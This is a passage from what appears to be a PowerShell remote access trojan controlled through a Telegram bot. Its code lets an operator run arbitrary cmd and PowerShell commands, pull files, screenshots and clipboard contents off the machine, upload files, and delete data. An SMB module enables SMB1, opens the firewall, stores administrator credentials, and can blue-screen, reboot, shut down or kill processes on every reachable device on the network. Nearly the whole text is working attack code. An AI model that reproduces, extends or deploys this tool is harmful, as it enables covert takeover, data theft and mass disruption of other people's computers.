    try {
        Get-ChildItem -LiteralPath $root -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object {
            if ($hits.Count -ge 60) { return }
            $f = $_
            if ($f.Length -gt 4MB) { return }
            try {
                $c = 0
                foreach ($ln in (Read-Text $f.FullName) -split "`r?`n") {
                    $c++
                    if ($ln -match $pat) {
                        $hits += ("{0}:{1}: {2}" -f $f.FullName, $c, $ln.Trim())
                        if ($hits.Count -ge 60) { break }
                    }
                }
            } catch {}
        }
    } catch {}
    if ($hits.Count -eq 0) { Send $chat "no matches for /$pat/ under $root" ; return }
    Send $chat ("$($hits.Count) match(es)`n-----`n" + ($hits -join "`n"))
}

function Cmd-Stat([string]$chat, [string]$arg) {
    $p = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
    if (-not $p -or -not (Test-Path -LiteralPath $p)) { Send $chat "no such path: $p"; return }
    $i = Get-Item -LiteralPath $p -Force
    $h = @"
path     : $($i.FullName)
type     : $(if($i.PSIsContainer){'directory'}else{'file'})
size     : $(if($i.PSIsContainer){'-'}else{$i.Length})
created  : $($i.CreationTime)
modified : $($i.LastWriteTime)
accessed : $($i.LastAccessTime)
attrs    : $($i.Attributes)
"@
    if (-not $i.PSIsContainer) {
        try { $h += "sha256   : " + (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash } catch {}
    }
    Send $chat $h
}

function Cmd-Tree([string]$chat, [string]$arg) {
    $root = if ($arg) { Resolve-Arg ((Tok $arg) | Select-Object -First 1) } else { $cwd }
    if (-not $root -or -not (Test-Path -LiteralPath $root -PathType Container)) { Send $chat "no dir: $root"; return }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine($root)
    $n = 0
    try {
        Get-ChildItem -LiteralPath $root -ErrorAction SilentlyContinue | Sort-Object PSIsContainer -Descending | Select-Object -First 120 | ForEach-Object {
            $n++
            $tag = if ($_.PSIsContainer) { '[D]' } else { '   ' }
            [void]$sb.AppendLine("  $tag $($_.Name)")
            if ($_.PSIsContainer) {
                Get-ChildItem -LiteralPath $_.FullName -ErrorAction SilentlyContinue | Select-Object -First 25 | ForEach-Object {
                    [void]$sb.AppendLine("        $(if($_.PSIsContainer){'[D]'}else{'   '}) $($_.Name)")
                }
            }
        }
    } catch {}
    [void]$sb.AppendLine("($n entries)")
    Send $chat $sb.ToString()
}

function Cmd-Mkdir([string]$chat, [string]$arg) {
    $p = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
    if (-not $p) { Send $chat 'usage: /mkdir <path>'; return }
    try { New-Item -ItemType Directory -Path $p -Force -ErrorAction Stop | Out-Null; Send $chat "created $p" } catch { Send $chat $_.Exception.Message }
}

function Cmd-Copy([string]$chat, [string]$arg, [bool]$move) {
    $t = Tok $arg
    if ($t.Count -lt 2) { Send $chat 'usage: /cp <src> <dst>'; return }
    $s = Resolve-Arg $t[0]
    $d = Resolve-Arg $t[1]
    if (-not (Test-Path -LiteralPath $s)) { Send $chat "no source: $s"; return }
    try {
        if ($move) { Move-Item -LiteralPath $s -Destination $d -Force -ErrorAction Stop }
        else {
            if ((Get-Item -LiteralPath $s).PSIsContainer) { Copy-Item -LiteralPath $s -Destination $d -Recurse -Force -ErrorAction Stop }
            else { Copy-Item -LiteralPath $s -Destination $d -Force -ErrorAction Stop }
        }
        Send $chat "$(if($move){'moved'}else{'copied'}) -> $d"
    } catch { Send $chat $_.Exception.Message }
}

function Cmd-Rm([string]$chat, [string]$arg) {
    $p = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
    if (-not $p) { Send $chat 'usage: /rm <path>'; return }
    if (-not (Test-Path -LiteralPath $p)) { Send $chat "no such path: $p"; return }
    try { Remove-Item -LiteralPath $p -Recurse -Force -ErrorAction Stop; Send $chat "deleted $p" } catch { Send $chat $_.Exception.Message }
}

# ============================== SMB FLEET ACTIONS ==============================
function Fleet-Bsod([string]$chat) {
    $n = @(Get-LiveNames)
    if ($n.Count -eq 0) { Send $chat 'No live SMB devices to hit.'; return }
    Send $chat ('BSOD -> ' + ($n -join ', '))
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) { $r = Invoke-RemoteBsod $h; [void]$sb.AppendLine("$h : $($r.out)") }
    Send $chat $sb.ToString()
}

function Fleet-Reboot([string]$chat) {
    $n = @(Get-LiveNames)
    if ($n.Count -eq 0) { Send $chat 'No live SMB devices.'; return }
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) { $r = Remote-Reboot $h; [void]$sb.AppendLine("$h : $(if($r.ok){'rebooting'}else{$r.out})") }
    Send $chat $sb.ToString()
}

function Fleet-Shutdown([string]$chat) {
    $n = @(Get-LiveNames)
    if ($n.Count -eq 0) { Send $chat 'No live SMB devices.'; return }
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) { $r = Remote-Shutdown $h; [void]$sb.AppendLine("$h : $(if($r.ok){'shutting down'}else{$r.out})") }
    Send $chat $sb.ToString()
}

function Fleet-DestroyTree([string]$chat, [string]$hostFilter, [string]$target) {
    if (-not $target) { Send $chat 'usage: /smb td all <name|pid> | /smb td <host> <name|pid>'; return }
    if ($hostFilter -eq 'all') {
        $n = @(Get-LiveNames)
        if ($n.Count -eq 0) { Send $chat 'No live SMB devices.'; return }
    } else { $n = @($hostFilter) }
    Send $chat ("tree destroy '$target' -> " + ($n -join ', '))
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) {
        $r = Destroy-RemoteTree $h $target
        [void]$sb.AppendLine("$h : $($r.out)")
    }
    Send $chat $sb.ToString()
}

# ============================== HELP ==============================
function Cmd-Help([string]$chat) {
    $h = @"
Telegram Remote Control
host: $env:COMPUTERNAME
cwd : $cwd

/help                    this list
/id                      your chat id and user id
/status                  host, cwd, admin, uptime

/smb help                full SMB command reference
/smb on                  enable SMB, firewall, share, auto-scan
/smb devices             list connected devices
/smb bsod all            BSOD every connected device
/smb td all <name>       destroy a process tree on every device

/pwd                     show current directory
/cd <path>               change directory
/ls [path]               list directory
/tree [path]             shallow tree view

/read <path> [start] [count]   read lines
/tail <path> [n]               last n lines
/dl <path>                     download whole file
/ul <path>                     upload a file, caption it /ul <target>
/write <path> <text>           overwrite file
/append <path> <text>          append to file
/edit <path> "<old>" "<new>"   replace in file
/find <pattern> [path]         search file contents
/stat <path>                   size, times, hash

/mkdir <path>            create directory
/cp <src> <dst>          copy
/mv <src> <dst>          move
/rm <path>               delete

/td <name|pid>           destroy process and every child
/procs                   top 25 processes
/kill <name|pid>         flat taskkill
/ps <code>               run PowerShell
/ip                      ipconfig /all
/whoami                  whoami /all
/log                     recent log

/shot                    screenshot
/wall <path>             set wallpaper
/msg <text>              popup box
/clip                    read clipboard

/lock                    lock workstation
/sleep                   suspend
/abort                   cancel pending shutdown
/exit                    stop the agent

Anything that is not a slash command runs in cmd.
Follow obscura_cyber
"@
    Send $chat $h
}

function Cmd-SmbHelp([string]$chat) {
    $h = @"
SMB COMMAND REFERENCE
---------------------
/smb help                this list
/smb on                  enable SMB1/2/3, open firewall, create share, start auto-scan
/smb off                 disable SMB2/3
/smb status              state, share name, stored account, device counts
/smb creds               show stored account with masked password
/smb user <user>         set remote account, e.g. WORKGROUP\Administrator
/smb pass <pass>         set remote password
/smb devices             list devices with ip, mac, account, last seen
/smb scan                force a device scan now
/smb shares              list local shares
/smb sessions            live SMB sessions
/smb files               files currently open on shares
/smb clear               wipe the stored device list

FLEET TARGETS
-------------
/smb td all <name|pid>   destroy process tree on every connected device
/smb td <host> <name|pid> destroy process tree on one device

/smb bsod all            BSOD every connected device
/smb bsod local          BSOD this machine
/smb bsod <host>         BSOD one device

/smb reboot all          reboot every connected device
/smb reboot local        reboot this machine
/smb reboot <host>       reboot one device

/smb shutdown all        shut down every connected device
/smb shutdown local      shut down this machine
/smb shutdown <host>     shut down one device

/smb wake <mac>          send magic packet

TREE DESTROY
------------
Walks the parent/child map from CIM, collects every descendant and
terminates deepest-first so supervisors cannot respawn. Remote runs
use a DCOM CIM session with the /smb user and /smb pass credentials,
falling back to taskkill /s. Examples:

/smb td all explorer.exe
/smb td WORKSTATION7 notepad
/smb td all 4120

REMOTE PATHS
------------
/smb files shows the paths clients have open. Reach them locally as
\\HOST\C$\... with type, /read, /dl, /write, /cp.

NOTES
-----
Set /smb user and /smb pass before any fleet action, and run the agent
elevated so SMB, DCOM and the BSOD driver can load. Without PsExec and
NotMyFault in %LOCALAPPDATA%\tgremote a fleet BSOD falls back to a
forced reboot and says so per host.
"@
    Send $chat $h
}

function Cmd-Status([string]$chat) {
    $up = (Get-Date) - $started
    $h = @"
host    : $env:COMPUTERNAME
user    : $env:USERNAME
cwd     : $cwd
admin   : $(Is-Admin)
uptime  : $([int]$up.TotalHours)h $($up.Minutes)m
smb     : $($script:smb.enabled)
share   : $($script:smb.share)
account : $($script:smb.user)
devices : $((@(Get-Devices)).Count) recorded / $((@(Get-LiveNames)).Count) live
errors  : $fails
last    : $lastErr
"@
    Send $chat $h
}

function Cmd-Smb([string]$chat, [string]$arg) {
    $sub, $rest = Split-2 $arg
    switch ($sub.ToLower()) {
        ''         { Send $chat 'usage: /smb help | on | off | status | devices | td all <name> | bsod all'; return }
        'help'     { Cmd-SmbHelp $chat; return }
        'on'       { Send $chat (Enable-SmbAccess); return }
        'off'      { Send $chat (Disable-SmbAccess); return }
        'status'   {
            Send $chat ("enabled : $($script:smb.enabled)`nshare   : $($script:smb.share)`naccount : $($script:smb.user)`npass    : $(Mask $script:smb.pass)`ndevices : $((@(Get-Devices)).Count) recorded`nlive    : $((@(Get-LiveNames)).Count)")
            return
        }
        'creds'    { Send $chat ("account: $($script:smb.user)`npass   : $(Mask $script:smb.pass)"); return }
        'user'     {
            if (-not $rest) { Send $chat "account = '$($script:smb.user)'"; return }
            $script:smb.user = $rest; Save-Smb; Send $chat "account = $rest"
            return
        }
        'pass'     {
            if (-not $rest) { Send $chat "pass = $(Mask $script:smb.pass)"; return }
            $script:smb.pass = $rest; Save-Smb; Send $chat 'password stored'
            return
        }
        'devices'  {
            if (-not $script:smb.enabled) { Send $chat 'SMB is off. /smb on first.'; return }
            Send $chat (Format-Devices)
            return
        }
        'scan'     {
            if (-not $script:smb.enabled) { Send $chat 'SMB is off.'; return }
            $d = @(Get-Devices)
            Send $chat ("scan done - $($d.Count) devices known, $((@(Get-LiveNames)).Count) live")
            return
        }
        'shares'   { $r = Run-PS 'Get-SmbShare | Select-Object Name,Path,Description | Format-Table -Auto | Out-String -Width 200'; Send $chat $r.out; return }
        'sessions' {
            $r = Run-PS 'Get-SmbSession | Select-Object ClientComputerName,ClientUserName,NumOpens,Dialect | Format-Table -Auto | Out-String -Width 200'
            Send $chat $r.out
            return
        }
        'files'    {
            $r = Run-PS 'Get-SmbOpenFile | Select-Object ClientComputerName,ClientUserName,Path | Format-Table -Auto | Out-String -Width 240'
            Send $chat $r.out
            return
        }
        'td'       {
            $a, $b = Split-2 $rest
            if (-not $b) { Fleet-DestroyTree $chat 'all' $a }
            else { Fleet-DestroyTree $chat $a $b }
            return
        }
        'bsod'     {
            switch ($rest.ToLower()) {
                'all'   { Fleet-Bsod $chat; return }
                'local' { Send $chat (Invoke-LocalBsod); return }
                ''      { Send $chat (Invoke-LocalBsod); return }
                default { $r = Invoke-RemoteBsod $rest; Send $chat "$rest : $($r.out)"; return }
            }
        }
        'reboot'   {
            switch ($rest.ToLower()) {
                'all'   { Fleet-Reboot $chat; return }
                'local' { & shutdown.exe /r /f /t 3 | Out-Null; Send $chat 'local reboot in 3s'; return }
                ''      { & shutdown.exe /r /f /t 3 | Out-Null; Send $chat 'local reboot in 3s'; return }
                default { $r = Remote-Reboot $rest; Send $chat "$rest : $(if($r.ok){'rebooting'}else{$r.out})"; return }
            }
        }
        'shutdown' {
            switch ($rest.ToLower()) {
                'all'   { Fleet-Shutdown $chat; return }
                'local' { & shutdown.exe /s /f /t 3 | Out-Null; Send $chat 'local shutdown in 3s'; return }
                ''      { & shutdown.exe /s /f /t 3 | Out-Null; Send $chat 'local shutdown in 3s'; return }
                default { $r = Remote-Shutdown $rest; Send $chat "$rest : $(if($r.ok){'shutting down'}else{$r.out})"; return }
            }
        }
        'wake'     {
            if (Wake $rest) { Send $chat "magic packet sent to $rest" } else { Send $chat 'usage: /smb wake aa:bb:cc:dd:ee:ff' }
            return
        }
        'clear'    {
            Remove-Item -LiteralPath $devFile -Force -ErrorAction SilentlyContinue
            Send $chat 'device list cleared'
            return
        }
        default    { Send $chat "unknown: /smb $sub - /smb help"; return }
    }
}

function Handle([string]$chat, [string]$text) {
    $text = $text.Trim()
    if ($text -eq '') { return }
    $cmd, $arg = Split-2 $text
    $c = $cmd.ToLower()

    switch ($c) {
        '/start'   { Cmd-Help $chat; return }
        '/help'    { Cmd-Help $chat; return }
        '/id'      { Send $chat "chat=$chat`nfrom=$curFrom"; return }
        '/status'  { Cmd-Status $chat; return }
        '/smb'     { Cmd-Smb $chat $arg; return }
        '/pwd'     { Send $chat $cwd; return }
        '/cd'      {
            if (-not $arg) { Send $chat $cwd; return }
            $t = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
            if ($t -and (Test-Path -LiteralPath $t -PathType Container)) { $cwd = $t; Send $chat "cwd = $cwd" }
            else { Send $chat "not a directory: $t" }
            return
        }
        '/ls'      {
            $t = if ($arg) { Resolve-Arg ((Tok $arg) | Select-Object -First 1) } else { $cwd }
            $r = Run-Cmd ("dir /a `"$t`"")
            Send $chat $r.out
            return
        }
        '/tree'    { Cmd-Tree $chat $arg; return }
        '/read'    { Cmd-Read $chat $arg; return }
        '/tail'    { Cmd-Tail $chat $arg; return }
        '/write'   { Cmd-Write $chat $arg $false; return }
        '/append'  { Cmd-Write $chat $arg $true; return }
        '/edit'    { Cmd-Edit $chat $arg; return }
        '/find'    { Cmd-Find $chat $arg; return }
        '/stat'    { Cmd-Stat $chat $arg; return }
        '/mkdir'   { Cmd-Mkdir $chat $arg; return }
        '/cp'      { Cmd-Copy $chat $arg $false; return }
        '/mv'      { Cmd-Copy $chat $arg $true; return }
        '/rm'      { Cmd-Rm $chat $arg; return }
        '/td'      { Send $chat (Destroy-Tree ((Tok $arg) | Select-Object -First 1)); return }
        '/dl'      {
            $t = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
            if (-not $t) { Send $chat 'usage: /dl <path>'; return }
            SendFile $chat $t 'document'
            return
        }
        '/ul'      { Send $chat 'Send me a file with the caption /ul <full target path>'; return }
        '/ps'      { if (-not $arg) { Send $chat 'usage: /ps <code>'; return }; $r = Run-PS $arg 300; Send $chat ("exit=$($r.code)`n" + $r.out); return }
        '/abort'   { & shutdown.exe /a 2>&1 | Out-Null; Send $chat 'abort sent'; return }
        '/lock'    { & rundll32.exe user32.dll,LockWorkStation; Send $chat 'locked'; return }
        '/sleep'   { & rundll32.exe powrprof.dll,SetSuspendState 0,1,0; Send $chat 'sleep sent'; return }
        '/shot'    { $p = Shot; SendFile $chat $p 'photo' "screen $env:COMPUTERNAME"; return }
        '/ip'      { $r = Run-Cmd 'ipconfig /all'; Send $chat $r.out; return }
        '/whoami'  { $r = Run-Cmd 'whoami /all'; Send $chat $r.out; return }
        '/procs'   {
            $r = Run-PS 'Get-Process | Sort-Object WS -Descending | Select-Object -First 25 Name,Id,@{n="MB";e={[int]($_.WS/1MB)}} | Format-Table -Auto | Out-String -Width 120'
            Send $chat $r.out
            return
        }
        '/kill'    { Send $chat (Stop-Tree $arg); return }
        '/wall'    {
            $t = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
            if (-not $t -or -not (Test-Path -LiteralPath $t)) { Send $chat 'usage: /wall <image path>'; return }
            $r = Run-PS "Add-Type -AssemblyName System.Windows.Forms; Add-Type -TypeDefinition 'using System.Runtime.InteropServices; public class W { [DllImport(`"user32.dll`")] public static extern int SystemParametersInfo(int a,int b,string c,int d);}'; [void][W]::SystemParametersInfo(20,0,'$t',3)"
            Send $chat 'wallpaper set'
            return
        }
        '/msg'     {
            if (-not $arg) { Send $chat 'usage: /msg <text>'; return }
            $r = Run-PS "Add-Type -AssemblyName System.Windows.Forms; \$s=New-Object -ComObject Wscript.Shell; [void]\$s.Popup('$arg',20,'$env:COMPUTERNAME',64)"
            Send $chat 'message shown'
            return
        }
        '/clip'    { $r = Run-PS 'Get-Clipboard -Raw'; Send $chat ("clipboard:`n" + $r.out); return }
        '/vol'     {
            if (-not $arg) { $r = Run-PS '(Get-AudioDevice -Playback).Volume'; Send $chat $r.out; return }
            $r = Run-PS "Set-AudioDevice -PlaybackVolume $arg"
            Send $chat "vol -> $arg"
            return
        }
        '/log'     { $r = Run-Cmd "type `"$log`""; Send $chat $r.out; return }
        '/exit'    { Send $chat 'stopping'; $script:running = $false; return }
        default {
            if ($c.StartsWith('/')) { Send $chat "unknown: $c - /help"; return }
            $r = Run-Cmd $text 180
            Send $chat ("[{0}] {1}`n{2}" -f $r.code, $cwd, $r.out)
            return
        }
    }
}

# ============================== MAIN ==============================
Log 'deleteWebhook'
try { [void](Invoke-RestMethod -Uri "$api/deleteWebhook" -Method Post -TimeoutSec 20) } catch { Log "deleteWebhook: $($_.Exception.Message)" }
try {
    $me = Invoke-RestMethod -Uri "$api/getMe" -TimeoutSec 20
    Log "bot @$($me.result.username)"
} catch { Log "getMe failed: $($_.Exception.Message)" }

if ($script:smb.enabled) { Log ('SMB bootstrap: ' + (Enable-SmbAccess)) }

if ($admins.Count -gt 0) { Send $admins[0] "online: $env:COMPUTERNAME`n/help" }

$lastScan = Get-Date

while ($running) {
    if (((Get-Date) - $lastScan).TotalSeconds -gt 90) {
        $lastScan = Get-Date
        if ($script:smb.enabled) { try { [void](Get-Devices) } catch { Log "scan: $($_.Exception.Message)" } }
    }

    $resp = Api 'getUpdates' @{ offset = $offset; timeout = 50; allowed_updates = '["message"]' }
    if (-not $resp -or -not $resp.ok) {
        $fails++
        Start-Sleep -Seconds ([Math]::Min(20, $fails * 2))
        continue
    }
    $fails = 0

    foreach ($u in $resp.result) {
        if ($u.update_id -ge $offset) { $offset = $u.update_id + 1 }

        $m = $u.message
        if (-not $m) { continue }
        $chat = $m.chat.id
        $from = $m.from.id
        if (-not (Is-Allowed $chat $from)) {
            Send $chat "denied (chat=$chat from=$from)"
            continue
        }
        $curFrom = $from

        if ($m.document) {
            if ($m.caption -match '^/ul\s+(.+)$') {
                $target = Resolve-Arg $Matches[1].Trim()
                try {
                    $fi = Invoke-RestMethod -Uri "$api/getFile?file_id=$($m.document.file_id)" -TimeoutSec 30
                    $url = "https://api.telegram.org/file/bot$token/$($fi.result.file_path)"
                    $par = Split-Path -Parent $target
                    if ($par -and -not (Test-Path -LiteralPath $par)) { New-Item -ItemType Directory -Path $par -Force | Out-Null }
                    Invoke-WebRequest -Uri $url -OutFile $target -UseBasicParsing -TimeoutSec 300
                    Send $chat "saved -> $target"
                } catch { Send $chat "upload failed: $($_.Exception.Message)" }
                continue
            }
        }

        if ($m.photo) {
            $ph = $m.photo[-1]
            try {
                $fi = Invoke-RestMethod -Uri "$api/getFile?file_id=$($ph.file_id)" -TimeoutSec 30
                $url = "https://api.telegram.org/file/bot$token/$($fi.result.FilePath)"
                $dst = Join-Path $dataDir ('in_' + (Get-Date -f 'yyyyMMdd_HHmmss') + '.jpg')
                Invoke-WebRequest -Uri $url -OutFile $dst -UseBasicParsing -TimeoutSec 120
                Send $chat "image saved: $dst"
            } catch { Send $chat "download failed: $($_.Exception.Message)" }
            continue
        }

        if ($m.text) {
            try { Handle $chat $m.text } catch { Send $chat ("ERROR: " + $_.Exception.Message); Log ("handle: " + $_.Exception.Message) }
        }
    }
}

Remove-Item -LiteralPath $lock -Force -ErrorAction SilentlyContinue
Log '=== STOP'
